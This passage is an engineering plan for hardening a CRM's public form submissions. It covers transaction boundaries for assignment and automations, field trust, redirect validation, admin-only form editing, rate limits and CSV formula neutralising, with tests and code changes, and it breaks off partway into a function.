# A2 — Public forms and form permissions

> **Migration numbers renumbered on 2026-12-04.** The owner's `0148_phone_standardization.sql` came first, and A9 runs first. The numbers in this file are the final ones; the authoritative list is in `docs/PHASE_A_STOP_SHIP_PLAN.md` (Global constraints).


## Section summary

Eleven tasks, about **4 developer-days** in total (owner decision 2 adds about 1 hour to A2-8: the Forms screens now hide create/edit from non-admins). Migration used: **0153** (`migrations/0153_form_redirect_https.sql`, Task A2-7 only).

| Task | What | Fixes | Effort |
|---|---|---|---|
| A2-1 | `distributeRecord` can run on the caller's transaction (deferred automation) | BE-2 prerequisite | S (2 h) |
| A2-2 | Shared `runLeadCreatedAfterCommit` for every lead-creation path | D1 (partial), BE-2 | S (1 h) |
| A2-3 | Public submit: assignment + webhook rows inside the transaction (savepoints); automations, app events, NBA, rollups, attribution, enquiry call after commit | BE-2 | M (5 h) |
| A2-4 | Real-DB smoke `scripts/form-submit-side-effects-smoke.ts` (round robin + create-task automation + cursor) | BE-2 proof | S (2 h) |
| A2-5 | Public submit uses only answers to the form's fields; no `_context`; UPDATE mode never touches status/source/existing phone | SEC-4 | M (4 h) |
| A2-6 | Signed-in `POST /api/form-fills` for contextual forms, with record-access + module-write checks; panel switched | SEC-4 | M (5 h) |
| A2-7 | Redirect must be `https://` (server, renderer, editor hint, migration 0153) | SEC-2 | S (3 h) |
| A2-8 | Create, edit, draft, publish, discard, archive, restore or delete a form: **workspace admins only** (decision 2); Forms screens hide those controls from everyone else | SEC-2 | S (4 h) |
| A2-9 | Public GET returns a fixed public shape (no draft/ids/settings) | SEC-13 | S (1 h) |
| A2-10 | Per-IP limit + per-form ceiling; honeypot enforced when Spam Protection is on | SEC-13 | S (3 h) |
| A2-11 | Shared CSV formula neutraliser across all CSV writers | SEC-15 | S (2 h) |

Order: A2-1 → A2-2 → (A2-4 Step 1-2 for a real red run) → A2-3 → A2-4 → A2-5 + A2-6 (**release together**) → A2-7 → A2-8 → A2-9 → A2-10 → A2-11. A2-7…A2-11 are independent of each other except that A2-9 imports `safeFormRedirectUrl` from A2-7 and A2-10 uses `FORM_HONEYPOT_FIELD` from A2-5.

### Verified state of the findings (2026-12-03, read against current code)

| Finding | Still open? | Where (current lines) |
|---|---|---|
| BE-2 | **Open.** `submitPublicForm` (`src/lib/repositories/forms-postgres.ts:571-734`) runs inside `withTransaction`; `distributeRecord(user, "LEAD", …)` (`:636`) and `runAutomationsForEvent(…)` (`:638`) are called without the client. `distributeRecord` opens its own transaction (`src/lib/server/distribution-engine.ts:781`). Same bug for the opportunity module (`forms-postgres.ts:829-831`), the activity module's automations (`:906-909`) and the task module's automations (`:954-959`). Form leads also never get a `LEAD_CREATED` webhook, app event, NBA refresh or report-rollup invalidation (all present in `createLeadForTenant`, `src/lib/repositories/leads-postgres.ts:504-605`). | |
| SEC-4 | **Open.** `_context.leadId` (`:600`), `_context.opportunityId` (`:665`), `_context.activityId` (`:683`, `:695`), `_context.ownerId` (`:697`) are trusted. `leadData = { ...payload, ...moduleData.lead }` (`:597`) and the UPDATE branch copies `source`/`status` (`:641-642`). `splitFormPayloadByModule` (`:739-770`) also copies any raw `module.field` key that is not on the form (`:764-768`). | |
| SEC-2 | **Open.** `redirectUrl` stored unvalidated (`:334` in `updateFormForTenant`; also via the draft → publish path `:426`), rendered by `window.location.href = config.redirectUrl` (`src/components/forms/public-form-renderer.tsx:246-249`). Edit routes (`src/app/api/forms/[id]/route.ts:24-49`, `…/publish/route.ts`, draft, versions restore) use `requireCurrentUser`; `updateFormForTenant`/`saveFormDraftForTenant`/`publishFormForTenant` have no creator/admin check. | |
| SEC-13 (small parts) | **Open.** One bucket per form (`:581-587`); `spamProtection` never read; `GET /api/public/forms/[identifier]` returns `formatFormRecord` incl. `draft`, `createdBy`, `publishedVersion` etc. (`forms-postgres.ts:540-552`). | |
| SEC-15 | **Open**, and wider than reported: three CSV writers have no neutraliser — `exports.ts:114-119` (`csvValue`), `crm.ts:1449-1454` (custom-report CSV, its own `csvValue`), `forms-postgres.ts:1036-1059` (form-submission CSV, hand-built). `toXlsxBuffer` (`exports.ts:185-203`) writes raw strings too. The payouts/partner-invoices neutraliser (`payouts.ts:851-855`, `partner-invoices.ts:511-515`) is an inline closure (not exported), misses `\t`/`\r`, and breaks negative numbers (`-5` → `'-5`). | |

How in-CRM "contextual forms" submit today (`src/components/forms/contextual-forms-panel.tsx:448-513`): answers for a module whose record id is in the context are sent with the normal authenticated `PATCH /api/leads|opportunities|activities/:id`. **Only when there is nothing to PATCH** (create placements `LEAD_CREATE`/`OPPORTUNITY_CREATE`, or detail placements where the answers belong to a module without an id — e.g. opportunity/activity/task answers on a lead page) does the panel call the **public** `POST /api/public/forms/:id/submit` with `_context`. So the contextual route only ever needs to *create* linked records, never to update a record by id. This is what Task A2-6 builds on.

Defaults chosen in this section (decision 1 at the bottom is answered; the rest are as planned):
- Create or change a form (edit, draft, publish, discard, archive, restore, delete) = workspace admin or platform admin only (owner decision 2). Everyone else keeps read access; partners never.
- `redirectUrl`: `https:` only (empty = no redirect). Existing bad values are blanked by migration 0153.
- Rate limits: the form's "Rate limit" number now means **per visitor (IP) per hour**; plus a fixed per-form ceiling of 2,000/hour.
- `spamProtection` on ⇒ honeypot field enforced (bot submissions are stored as `SPAM`, no lead is created, the bot still gets a success response).
- Public UPDATE mode never overwrites a non-empty phone/email of an existing lead and never touches status/source.
- Assignment for form records runs inside the submission transaction; automations, app events, NBA and the voice-bot enquiry call run after commit.

---

### Task A2-1: `distributeRecord` can run on the caller's transaction  (fixes: BE-2 prerequisite)

> **Coordinator note (read first):** this is the single shared change to `distributeRecord`. A3-7 also needs it and must reuse this exact signature (`unit?: CreateUnitOfWork`), so do A2-1 before A3-7.

**Why:** The form submission must assign the new lead on the same connection that inserted it (it isn't committed yet). `distributeRecord` always opened its own transaction and fired its `*_DISTRIBUTION_SUCCESS/FAILED` automation immediately. Give it an optional unit of work (`{ tx, afterCommit }`, the same shape `createLeadForTenant` already uses) so the update/cursor/log happen on `tx` and the automation is deferred.

**Files:**
- Modify `src/lib/server/distribution-engine.ts:767-813` (`distributeRecord`).
- Modify `src/lib/server/module-entitlements.ts:45-53` (`isModuleEnabledForTenant` gets an optional `client`).
- Test `tests/distribution-engine-postgres.test.ts` (append one `it` inside the existing `describe("direct Postgres distribution engine")`, e.g. after the test at `:1008-1016`).

**Interfaces:**
- Consumes: `CreateUnitOfWork` from `src/lib/repositories/create-unit-of-work.ts` (`{ tx: TransactionClient; afterCommit: Array<() => Promise<unknown>> }`).
- Produces: `distributeRecord(user, entityTypeInput: string, entityId: string, record: Record<string, unknown>, unit?: CreateUnitOfWork): Promise<DistributionResult>`; `isModuleEnabledForTenant(tenantId, moduleKey, client?: Queryable): Promise<boolean>`. All existing callers (4-arg) behave exactly as before.

- [ ] **Step 1: Write the failing test** — append to `tests/distribution-engine-postgres.test.ts` inside the main `describe`:

```ts
  it("runs on the caller's open transaction and defers the distribution automation until after commit (BE-2)", async () => {
    pushRule({
      id: "rule-tx",
      tenantId: "tenant-1",
      name: "Form leads",
      entityType: "LEAD",
      priority: 10,
      strategy: "ROUND_ROBIN",
      roundRobinCursor: 0,
      targets: [{ userId: "user-1" }, { userId: "user-2" }],
    });
    state.users.push({ id: "user-1", name: "A", email: "a@example.com" }, { id: "user-2", name: "B", email: "b@example.com" });
    state.leads.push({ id: "lead-1", tenantId: "tenant-1", ownerId: null });

    const { withTransaction } = await import("@/lib/db/transaction");
    const { distributeRecord } = await import("@/lib/server/distribution-engine");
    const tx = { query: vi.fn().mockResolvedValue({ rows: [] }) };
    const afterCommit: Array<() => Promise<unknown>> = [];

    const result = await distributeRecord({ id: "public-form", tenantId: "tenant-1" }, "LEAD", "lead-1", { source: "FORM" }, { tx, afterCommit });

    expect(result.assignedUserId).toBe("user-2");
    expect(state.leads[0].ownerId).toBe("user-2");
    expect(state.rules[0].roundRobinCursor).toBe(1);
    // No second connection/transaction was opened...
    expect(withTransaction).not.toHaveBeenCalled();
    // ...the rule lock was taken on the caller's transaction...
    expect(tx.query).toHaveBeenCalledWith("select pg_advisory_xact_lock(hashtext($1))", ["assignment-rule:rule-tx"]);
    // ...and the automation waits for the caller's commit.
    expect(runAutomationsForEventMock).not.toHaveBeenCalled();
    expect(afterCommit).toHaveLength(1);
    await afterCommit[0]();
    expect(runAutomationsForEventMock).toHaveBeenCalledWith(
      expect.anything(),
      "LEAD_DISTRIBUTION_SUCCESS",
      "LEAD",
      "lead-1",
      expect.objectContaining({ assignedUserId: "user-2" }),
    );
  });
```

- [ ] **Step 2: Run it, expected failure**
  `npx vitest run tests/distribution-engine-postgres.test.ts -t "caller's open transaction"`
  Expected: FAIL — `withTransaction` *was* called (the 5th argument is ignored today) and `runAutomationsForEventMock` was called before `afterCommit` ran (`expected "spy" to not be called`).

- [ ] **Step 3: Implementation**

`src/lib/server/module-entitlements.ts` — replace lines 45-53:

```ts
// `client`: read on the caller's transaction (e.g. a public form submission, which has no request
// tenant context for RLS and must not take a second pooled connection while it holds one).
export async function isModuleEnabledForTenant(tenantId: string | null | undefined, moduleKey: string, client?: Queryable): Promise<boolean> {
  if (!tenantId) return false;
  const row = await queryOne<{ status: ModuleStatus }>(
    `select status from "TenantModuleEntitlement" where "tenantId" = $1 and "moduleKey" = $2 limit 1`,
    [tenantId, moduleKey],
    client,
  );
  if (!row?.status) return true; // no explicit row (or no status) -> defaults enabled
  return row.status === "ENABLED" || row.status === "TRIAL";
}
```
and change the import on line 3 to `import { query, queryOne, type Queryable } from "@/lib/db/query";`.

`src/lib/server/distribution-engine.ts` — add the import near the top (next to the `withTransaction` import on line 4):

```ts
import type { CreateUnitOfWork } from "@/lib/repositories/create-unit-of-work";
```

Replace `distributeRecord` (lines 767-813) with:

```ts
// `unit` (BE-2): run on the caller's open transaction instead of a new one. Used when the record
// was inserted on that transaction and isn't committed yet (public form submissions) -- a second
// connection can't see it, so the owner update would match no row while the round-robin cursor
// still advanced. The `*_DISTRIBUTION_SUCCESS/FAILED` automation is pushed to `unit.afterCommit`
// (automations open their own transactions and must see the committed record).
export async function distributeRecord(
  user: TenantUser,
  entityTypeInput: string,
  entityId: string,
  record: Record<string, unknown>,
  unit?: CreateUnitOfWork,
): Promise<DistributionResult> {
  const tenantId = tenantIdFor(user);
  const entityType = normalizeEntityType(entityTypeInput);

  if (!(await isModuleEnabledForTenant(tenantId, "DISTRIBUTION", unit?.tx))) {
    return { assignedUserId: null, ruleId: null, strategy: null, reason: "Distribution module disabled for tenant" };
  }

  const assign = async (client: TransactionClient) => {
    const resolved = await resolveDistribution(tenantId, entityType, record, false, client);

    if (resolved.result.assignedUserId) {
      const table = entityType === "OPPORTUNITY" ? '"Opportunity"' : '"Lead"';
      await execute(
        `update ${table} set "ownerId" = $1, "updatedAt" = $2 where "tenantId" = $3 and id = $4`,
        [resolved.result.assignedUserId, new Date().toISOString(), tenantId, entityId],
        client,
      );

      await writeAssignmentLog(
        {
          tenantId,
          ruleId: resolved.result.ruleId,
          entityType,
          entityId,
          assignedUserId: resolved.result.assignedUserId,
          strategy: resolved.result.strategy,
          reason: resolved.result.reason,
          trace: resolved.trace,
        },
        client,
      );
    }

    return resolved.result;
  };
  const result = unit ? await assign(unit.tx) : await withTransaction(user, assign);

  const eventSuffix = result.assignedUserId ? "DISTRIBUTION_SUCCESS" : "DISTRIBUTION_FAILED";
  const fireAutomation = () =>
    runAutomationsForEvent(user, `${entityType}_${eventSuffix}`, entityType, entityId, { ...record, ...result }).catch(() => undefined);
  if (unit) unit.afterCommit.push(fireAutomation);
  else await fireAutomation();

  return result;
}
```
(The old local `let trace` was assigned but never read; it is dropped.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/distribution-engine-postgres.test.ts` → all tests pass (the new one plus the ~40 existing ones, which use the 4-argument form).

- [ ] **Step 5: Verify**
  - `npx vitest run tests/feature-module-entitlements.test.ts tests/leads-postgres.test.ts tests/lead-atomic-writes.test.ts` → pass (they mock `isModuleEnabledForTenant`/`distributeRecord`; the extra optional parameter doesn't change them).
  - `npx tsc --noEmit -p .` → no errors.
  - `/usr/bin/grep -rn "distributeRecord(" src | wc -l` — every existing call still has 4 arguments; nothing else changes behaviour in this task.

---
### Task A2-2: One shared "after a lead is created" step  (fixes: D1 partial, BE-2 prerequisite)

**Why:** `createLeadForTenant` runs LEAD_CREATED automations, the voice-bot enquiry call, the marketplace app event, the NBA refresh and the report-rollup invalidation after commit; the form path runs only some of these. Pulling them into one exported function lets the form path (A2-3) use exactly the same follow-up work, so form leads stop behaving differently from leads created in the app/API/import. Full convergence on `createLeadForTenant` is not done here (see Risks: it attributes `createdBy`/audit to the caller and assigns after commit, which would leave the form's task module ownerless).

**Files:**
- Modify `src/lib/repositories/leads-postgres.ts:593-605` (the `complete` closure inside `createLeadForTenant`) and add a new exported function just above `createLeadForTenant` (after `queueEnquiryCall`, line 502).
- Test `tests/lead-atomic-writes.test.ts` (append a new `describe` at the end of the file; reuses the file's existing mocks at `:8-62`).

**Interfaces:**
- Produces: `export async function runLeadCreatedAfterCommit(user: TenantUser, lead: Record<string, any> & { id: string }, options: { enquiryCall: boolean }): Promise<void>` — never throws.
- Consumes: `runAutomationsForEvent`, `queueEnquiryCall`, `enqueueAppEvent`, `refreshNextBestActionsForRecord`, `invalidateReportRollupsForTenant` (all already imported in leads-postgres.ts).

- [ ] **Step 1: Write the failing test** — append to `tests/lead-atomic-writes.test.ts`:

```ts
describe("runLeadCreatedAfterCommit (one follow-up path for every way a lead is created)", () => {
  beforeEach(() => {
    resetAllMocks();
  });

  it("runs LEAD_CREATED automations, the app event, the NBA refresh and rollup invalidation for the lead it is given", async () => {
    const { runLeadCreatedAfterCommit } = await import("@/lib/repositories/leads-postgres");
    const lead = { id: "lead-9", ownerId: "rep-1", source: "FORM" };

    await runLeadCreatedAfterCommit(user, lead, { enquiryCall: false });

    expect(automationMocks.runAutomationsForEvent).toHaveBeenCalledWith(user, "LEAD_CREATED", "LEAD", "lead-9", lead);
    expect(marketplaceMocks.enqueueAppEvent).toHaveBeenCalledWith("tenant-a", "LEAD_CREATED", lead);
    expect(nbaMocks.refreshNextBestActionsForRecord).toHaveBeenCalledWith(user, "LEAD", "lead-9");
    expect(rollupMocks.invalidateReportRollupsForTenant).toHaveBeenCalledWith("tenant-a");
    // Assignment is the caller's job (createLeadForTenant assigns first; forms assign in their transaction).
    expect(distributionMocks.distributeRecord).not.toHaveBeenCalled();
  });

  it("never throws when an automation or the app event fails, and still runs the rest", async () => {
    automationMocks.runAutomationsForEvent.mockRejectedValueOnce(new Error("automation down"));
    marketplaceMocks.enqueueAppEvent.mockRejectedValueOnce(new Error("bus down"));
    const { runLeadCreatedAfterCommit } = await import("@/lib/repositories/leads-postgres");

    await expect(runLeadCreatedAfterCommit(user, { id: "lead-9" }, { enquiryCall: false })).resolves.toBeUndefined();
    expect(nbaMocks.refreshNextBestActionsForRecord).toHaveBeenCalledWith(user, "LEAD", "lead-9");
    expect(rollupMocks.invalidateReportRollupsForTenant).toHaveBeenCalledWith("tenant-a");
  });
});
```

- [ ] **Step 2: Run it, expected failure**
  `npx vitest run tests/lead-atomic-writes.test.ts -t "runLeadCreatedAfterCommit"`
  Expected: FAIL — `runLeadCreatedAfterCommit is not a function`.

- [ ] **Step 3: Implementation** — in `src/lib/repositories/leads-postgres.ts`:

Insert after `queueEnquiryCall` (after line 502):

```ts
// What follows the creation of any lead, once it is committed (D1: forms, the app, the API and
// imports used to differ here). Assignment is not part of it: the caller assigns first (or, for
// a public form, inside its own transaction) and passes the lead with its owner. Never throws.
export async function runLeadCreatedAfterCommit(user: TenantUser, lead: Record<string, any> & { id: string }, options: { enquiryCall: boolean }) {
  await runAutomationsForEvent(user, "LEAD_CREATED", "LEAD", lead.id, lead).catch(() => undefined);
  if (options.enquiryCall && user.tenantId) await queueEnquiryCall(user.tenantId, lead);
  await enqueueAppEvent(user.tenantId, "LEAD_CREATED", lead).catch(() => undefined);
  await refreshNextBestActionsForRecord(user, "LEAD", lead.id);
  await invalidateReportRollupsForTenant(user.tenantId).catch(() => undefined);
}
```

Replace the `complete` closure (lines 593-602) with:

```ts
  const complete = async () => {
    const distribution = await distributeRecord(user, "LEAD", raw.id, raw).catch(() => null);
    const rawWithOwner = distribution?.assignedUserId ? { ...raw, ownerId: distribution.assignedUserId, assignedUserId: distribution.assignedUserId } : raw;
    await runLeadCreatedAfterCommit(user, rawWithOwner, { enquiryCall: !user.bulkCreate });
    return maskLead(user, rawWithOwner);
  };
```
(`queueEnquiryCall` already swallows its own errors; `refreshNextBestActionsForRecord` already catches — same as before.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/lead-atomic-writes.test.ts` → all pass (the existing "runs distribution/automations/NBA/rollups only after commit" tests keep passing because the order — distribute, automations, enquiry call, app event, NBA, rollups — is unchanged).

- [ ] **Step 5: Verify**
  `npx vitest run tests/leads-postgres.test.ts tests/leads-crud.test.ts` → pass. `npx tsc --noEmit -p .` → no errors. `npx tsx scripts/voice-bot-triggers-smoke.ts` → "Voice bot triggers smoke: N checks passed" (it covers the enquiry call queued by lead creation).

---

### Task A2-3: Public form submissions assign inside their transaction; follow-up work after commit  (fixes: BE-2)

> **Coordinator note (read first):** don't add a local `bestEffortInTransaction`. Use the shared `bestEffort(client, label, fn)` from `src/lib/db/transaction-safety.ts`, which Task A3-1 creates. A3-1 and A3-2 are done before this task (see the order in `docs/PHASE_A_STOP_SHIP_PLAN.md`). Wherever this task's code calls `bestEffortInTransaction(client, name, fn)`, write `bestEffort(client, name, fn)` instead.

**Why:** Today a form lead is inserted on transaction A while assignment and automations run on other connections that can't see it: the owner update matches no row (but the round-robin cursor and assignment log still advance), "create task"/"log activity" automations block on the FK until the 30 s statement timeout, and each submission holds two of the 10 pool connections. After this task all writes (including assignment and the webhook outbox rows) happen on A; automations, app events, NBA, rollups, attribution and the enquiry call run after commit. A failing assignment/webhook step is isolated with a savepoint so it can never lose the enquiry.

**Files:**
- Modify `src/lib/repositories/forms-postgres.ts`:
  - imports, lines 1-12;
  - add helper `bestEffortInTransaction` after `updateReturning` (after line 179);
  - replace `submitPublicForm`, lines 571-735;
  - `upsertOpportunityFromFormModule` lines 778-847 (input type `:784`, `:792-793`, `:796-811`, `:837-844`);
  - `upsertActivityFromFormModule` lines 849-928 (`:856`, `:871`, `:878`, `:886`, `:917-925`);
  - `upsertTaskFromFormModule` lines 930-976 (`:938`, `:961-973`).
- Modify `tests/forms-postgres.test.ts:13-15` (the `withTransaction` mock must hand a client that can run `savepoint` statements).
- Create test `tests/forms-public-submit.test.ts`.

**Interfaces:**
- Consumes: `distributeRecord(…, unit)` (A2-1), `runLeadCreatedAfterCommit` (A2-2), `enqueueWebhookEvent(tenantId, type, payload, client)` (`src/lib/server/webhook-outbox.ts:68`), `enqueueAppEvent(tenantId, type, payload)` (`src/lib/server/marketplace-events.ts:48`), `CreateUnitOfWork`.
- Produces: `submitPublicForm(identifier, payload)` — same signature and return shape `{ success, leadId, opportunityId, warnings }`. New internal `bestEffortInTransaction(client, name, step)`.

- [ ] **Step 1: Write the failing test** — create `tests/forms-public-submit.test.ts`:

```ts
import { beforeEach, describe, expect, it, vi } from "vitest";

// BE-2: everything a public form submission writes happens on its own transaction (assignment
// included); everything that opens its own connection runs after commit.
const events = vi.hoisted(() => [] as string[]);
const fakeClient = vi.hoisted(() => ({ query: vi.fn() }));
const db = vi.hoisted(() => ({ query: vi.fn(), queryOne: vi.fn(), execute: vi.fn() }));
const mocks = vi.hoisted(() => ({
  distributeRecord: vi.fn(),
  runAutomationsForEvent: vi.fn(),
  enqueueWebhookEvent: vi.fn(),
  enqueueAppEvent: vi.fn(),
  runLeadCreatedAfterCommit: vi.fn(),
  recordAttributionTouch: vi.fn(),
  checkRateLimit: vi.fn(),
}));

vi.mock("@/lib/db/query", () => ({
  query: db.query,
  queryOne: db.queryOne,
  execute: db.execute,
  queryAsSystem: vi.fn(),
  jsonbParam: (value: unknown) => JSON.stringify(value ?? null),
}));
vi.mock("@/lib/db/transaction", () => ({
  withTransaction: vi.fn(async (_user: unknown, fn: (client: unknown) => Promise<unknown>) => {
    events.push("begin");
    const result = await fn(fakeClient);
    events.push("commit");
    return result;
  }),
}));
vi.mock("@/lib/server/distribution-engine", () => ({ distributeRecord: mocks.distributeRecord }));
vi.mock("@/lib/repositories/automations-postgres", () => ({ runAutomationsForEvent: mocks.runAutomationsForEvent }));
vi.mock("@/lib/server/webhook-outbox", () => ({ enqueueWebhookEvent: mocks.enqueueWebhookEvent }));
vi.mock("@/lib/server/marketplace-events", () => ({ enqueueAppEvent: mocks.enqueueAppEvent }));
vi.mock("@/lib/repositories/leads-postgres", () => ({ runLeadCreatedAfterCommit: mocks.runLeadCreatedAfterCommit }));
vi.mock("@/lib/server/marketing-journeys", () => ({ recordAttributionTouch: mocks.recordAttributionTouch }));
vi.mock("@/lib/server/entitlements", () => ({
  assertFeatureEnabled: vi.fn(async () => undefined),
  isFeatureEnabledForTenant: vi.fn(async () => true),
}));
vi.mock("@/lib/server/rate-limit", () => ({ checkRateLimit: mocks.checkRateLimit }));
vi.mock("@/lib/repositories/custom-field-values-postgres", () => ({ saveCustomFieldValues: vi.fn(async () => []) }));
vi.mock("@/lib/repositories/lead-statuses-postgres", () => ({ resolveLeadStatusForWrite: vi.fn(async () => "NEW") }));
vi.mock("@/lib/server/date-format", () => ({ formatExportDateValue: (value: unknown) => value, getTenantTimeZone: vi.fn(async () => "UTC") }));

const FORM = {
  id: "form-1",
  tenantId: "tenant-1",
  name: "Admissions enquiry",
  description: null,
  fields: [
    { id: "email", label: "Email", mapping: "lead.email" },
    { id: "course", label: "Course", mapping: "opportunity.title", sourceModule: "opportunity" },
    { id: "notes", label: "Notes", mapping: "activity.notes", sourceModule: "activity" },
    { id: "task", label: "Task", mapping: "task.title", sourceModule: "task" },
  ],
  config: { duplicateAction: "CREATE" },
  isActive: true,
  submitButtonText: "Submit",
  successMessage: "Thanks",
  redirectUrl: null,
  spamProtection: false,
  rateLimit: 10,
  duplicateAction: "CREATE",
  defaultOwnerId: "owner-1",
  theme: "default",
  createdAt: "2026-01-01T00:00:00.000Z",
  updatedAt: "2026-01-01T00:00:00.000Z",
};

function routeDb(overrides: { existingLead?: Record<string, unknown> | null; form?: Record<string, unknown> } = {}) {
  db.queryOne.mockImplementation(async (sql: string) => {
    const text = String(sql);
    if (text.includes('from "Form" where id')) return overrides.form ?? FORM;
    if (text.includes('from "User" where') && text.includes("'ACTIVE'")) return { id: "fallback-user" };
    if (text.includes('from "Lead" where "tenantId" = $1 and email')) return overrides.existingLead ?? null;
    if (text.includes('select "ownerId" from "Lead"')) return { ownerId: "rep-1" };
    if (text.includes('from "ObjectDefinition"')) return { id: "object-def-1" };
    if (text.includes('from "ActivityType"')) return { id: "activity-type-1" };
    if (text.includes('insert into "Lead"')) return { id: "lead-1", name: "Website Lead", email: "student@example.com", ownerId: null, source: "FORM" };
    if (text.includes('insert into "Opportunity"')) return { id: "opp-1", tenantId: "tenant-1", leadId: "lead-1", ownerId: null };
    if (text.includes('insert into "Activity"')) return { id: "activity-1", leadId: "lead-1", opportunityId: "opp-1" };
    if (text.includes('insert into "Task"')) return { id: "task-1", leadId: "lead-1", opportunityId: "opp-1" };
    if (text.includes('insert into "FormSubmission"')) return { id: "submission-1" };
    if (text.includes('update "Lead"')) return { id: "lead-existing" };
    return null;
  });
  db.query.mockImplementation(async (sql: string) =>
    String(sql).includes('from "OpportunityType"') ? [{ id: "type-1", stages: [{ id: "stage-1", name: "New" }] }] : [],
  );
  db.execute.mockResolvedValue(1);
}

beforeEach(() => {
  events.length = 0;
  db.query.mockReset();
  db.queryOne.mockReset();
  db.execute.mockReset();
  fakeClient.query.mockReset().mockResolvedValue({ rows: [] });
  mocks.distributeRecord.mockReset().mockImplementation(async (_user: unknown, entityType: string) => {
    events.push(`distribute:${entityType}`);
    return { assignedUserId: "rep-1", ruleId: "rule-1", strategy: "ROUND_ROBIN", reason: "Matched" };
  });
  mocks.runAutomationsForEvent.mockReset().mockImplementation(async (_user: unknown, eventType: string) => {
    events.push(`automation:${eventType}`);
    return [];
  });
  mocks.enqueueWebhookEvent.mockReset().mockImplementation(async (_tenantId: unknown, eventType: string) => {
    events.push(`webhook:${eventType}`);
  });
  mocks.enqueueAppEvent.mockReset().mockImplementation(async (_tenantId: unknown, eventType: string) => {
    events.push(`appEvent:${eventType}`);
  });
  mocks.runLeadCreatedAfterCommit.mockReset().mockImplementation(async () => {
    events.push("leadCreatedAfterCommit");
  });
  mocks.recordAttributionTouch.mockReset().mockImplementation(async () => {
    events.push("attribution");
  });
  mocks.checkRateLimit.mockReset().mockResolvedValue({ allowed: true, remaining: 9, resetSeconds: 3600 });
  routeDb();
});

describe("submitPublicForm: transaction boundaries (BE-2)", () => {
  it("assigns on the submission's own transaction and runs automations, app events and attribution only after commit", async () => {
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitPublicForm("form-1", {
      "lead.email": "student@example.com",
      "opportunity.title": "MBA",
      "activity.notes": "Call me after 6",
      "task.title": "Call the student",
      utm_source: "google",
    });

    expect(result).toMatchObject({ success: true, leadId: "lead-1", opportunityId: "opp-1" });
    expect(mocks.distributeRecord).toHaveBeenCalledWith(expect.objectContaining({ tenantId: "tenant-1" }), "LEAD", "lead-1", expect.anything(), expect.objectContaining({ tx: fakeClient }));
    expect(mocks.distributeRecord).toHaveBeenCalledWith(expect.objectContaining({ tenantId: "tenant-1" }), "OPPORTUNITY", "opp-1", expect.anything(), expect.objectContaining({ tx: fakeClient }));

    const commit = events.indexOf("commit");
    expect(commit).toBeGreaterThan(-1);
    for (const inside of ["distribute:LEAD", "webhook:LEAD_CREATED", "distribute:OPPORTUNITY", "webhook:OPPORTUNITY_CREATED"]) {
      expect(events.indexOf(inside), inside).toBeGreaterThan(-1);
      expect(events.indexOf(inside), inside).toBeLessThan(commit);
    }
    for (const after of [
      "leadCreatedAfterCommit",
      "automation:OPPORTUNITY_CREATED",
      "appEvent:OPPORTUNITY_CREATED",
      "automation:ACTIVITY_CREATED",
      "automation:ACTIVITY_CREATED_ON_OPPORTUNITY",
      "automation:TASK_CREATED_ON_OPPORTUNITY",
      "automation:TASK_CREATED_ON_LEAD",
      "attribution",
    ]) {
      expect(events.indexOf(after), after).toBeGreaterThan(commit);
    }
    // The follow-up work gets the lead with the owner chosen inside the transaction.
    expect(mocks.runLeadCreatedAfterCommit).toHaveBeenCalledWith(
      expect.objectContaining({ tenantId: "tenant-1" }),
      expect.objectContaining({ id: "lead-1", ownerId: "rep-1" }),
      { enquiryCall: true },
    );
  });

  it("keeps the enquiry when assignment fails: only the assignment's own writes are rolled back (savepoint)", async () => {
    mocks.distributeRecord.mockReset().mockRejectedValue(new Error("assignment exploded"));
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");

    const result = await submitPublicForm("form-1", { "lead.email": "student@example.com" });

    expect(result.leadId).toBe("lead-1");
    const statements = fakeClient.query.mock.calls.map((call) => String(call[0]));
    expect(statements).toContain("savepoint form_lead_distribution");
    expect(statements).toContain("rollback to savepoint form_lead_distribution");
    expect(events.indexOf("leadCreatedAfterCommit")).toBeGreaterThan(events.indexOf("commit"));
  });

  it("runs no follow-up work when the submission's transaction fails", async () => {
    const base = db.queryOne.getMockImplementation()!;
    db.queryOne.mockImplementation(async (sql: string, values?: unknown[]) =>
      String(sql).includes('insert into "FormSubmission"') ? Promise.reject(new Error("db down")) : base(sql, values),
    );
    const { submitPublicForm } = await import("@/lib/repositories/forms-postgres");

    await expect(submitPublicForm("form-1", { "lead.email": "student@example.com", "task.title": "Call" })).rejects.toThrow("db down");
    expect(events).not.toContain("commit");
    expect(mocks.runLeadCreatedAfterCommit).not.toHaveBeenCalled();
    expect(mocks.runAutomationsForEvent).not.toHaveBeenCalled();
  });
});
```

- [ ] **Step 2: Run it, expected failure**
  `npx vitest run tests/forms-public-submit.test.ts`
  Expected: FAIL — first test: `distributeRecord` called with only 4 arguments (no `{ tx }`), `automation:*` events appear before `commit`, `runLeadCreatedAfterCommit` is not exported/used (`webhook:LEAD_CREATED` never appears); second test: no `savepoint` statement; third test: passes or fails depending on order (automations currently run before the failure) — it must pass after Step 3.

- [ ] **Step 3: Implementation** — all in `src/lib/repositories/forms-postgres.ts`.

(a) Imports (lines 1-12): replace line 4 `import { queueEnquiryCall } from "@/lib/repositories/leads-postgres";` with

```ts
import { runLeadCreatedAfterCommit } from "@/lib/repositories/leads-postgres";
import type { CreateUnitOfWork } from "@/lib/repositories/create-unit-of-work";
import { enqueueWebhookEvent } from "@/lib/server/webhook-outbox";
import { enqueueAppEvent } from "@/lib/server/marketplace-events";
```

(b) After `updateReturning` (after line 179) add:

```ts
// A best-effort step on a form submission's transaction (assignment, webhook outbox rows). If it
// fails, only its own writes are undone: without the savepoint, a failed statement aborts the whole
// transaction and the enquiry itself would be lost.
async function bestEffortInTransaction<T>(client: Queryable, name: string, step: () => Promise<T>): Promise<T | null> {
  await client.query(`savepoint ${name}`);
  try {
    const result = await step();
    await client.query(`release savepoint ${name}`);
    return result;
  } catch (error) {
    await client.query(`rollback to savepoint ${name}`);
    console.warn(`Form submission: ${name} skipped`, error instanceof Error ? error.message : error);
    return null;
  }
}
```

(c) Replace `submitPublicForm` (lines 571-735) with:

```ts
// BE-2: the submission's own transaction does every write, including assignment (on the same
// connection, so the new lead/opportunity is visible to it) and the durable webhook outbox rows.
// What opens its own connection -- automations, app events, NBA refresh, report rollups,
// attribution and the voice bot enquiry call -- is collected in `afterCommit` and runs once the
// records are committed.
export async function submitPublicForm(identifier: string, payload: Record<string, unknown>) {
